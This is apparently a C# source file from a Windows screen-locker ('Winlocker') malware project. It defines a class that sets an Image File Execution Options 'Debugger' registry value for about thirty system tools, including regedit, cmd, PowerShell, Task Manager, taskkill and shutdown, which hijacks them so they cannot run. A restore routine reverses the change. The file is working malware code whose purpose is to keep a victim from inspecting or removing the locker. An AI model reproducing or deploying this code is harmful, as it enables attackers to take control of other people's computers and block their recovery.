namespace Winlocker;

internal static class IfeoBlock
{
    public static readonly string[] Targets =
    {
        "regedit.exe", "regedt32.exe", "cmd.exe", "powershell.exe", "pwsh.exe",
        "taskmgr.exe", "msconfig.exe", "mmc.exe", "gpedit.msc", "secpol.msc",
        "eventvwr.exe", "services.msc", "devmgmt.msc", "diskmgmt.msc",
        "compmgmt.msc", "lusrmgr.msc", "control.exe", "taskkill.exe",
        "shutdown.exe", "wscript.exe", "cscript.exe", "mshta.exe", "reg.exe",
        "net.exe", "net1.exe", "sc.exe", "powershell_ise.exe", "wt.exe",
        "bash.exe", "wsl.exe", "notepad.exe"
    };

    public static void Apply()
    {
        string dbg = @"C:\Windows\System32\rundll32.exe";
        foreach (var t in Targets)
        {
            string k = $@"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\{t}";
            RegistryBlock.BackupAndSet("HKLM", k, "Debugger", dbg);
        }
        Logger.Write("ifeo applied");
    }

    public static void Restore()
    {
        foreach (var t in Targets)
        {
            string k = $@"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\{t}";
            RegistryBlock.Restore("HKLM", k, "Debugger");
        }
        Logger.Write("ifeo restored");
    }
}
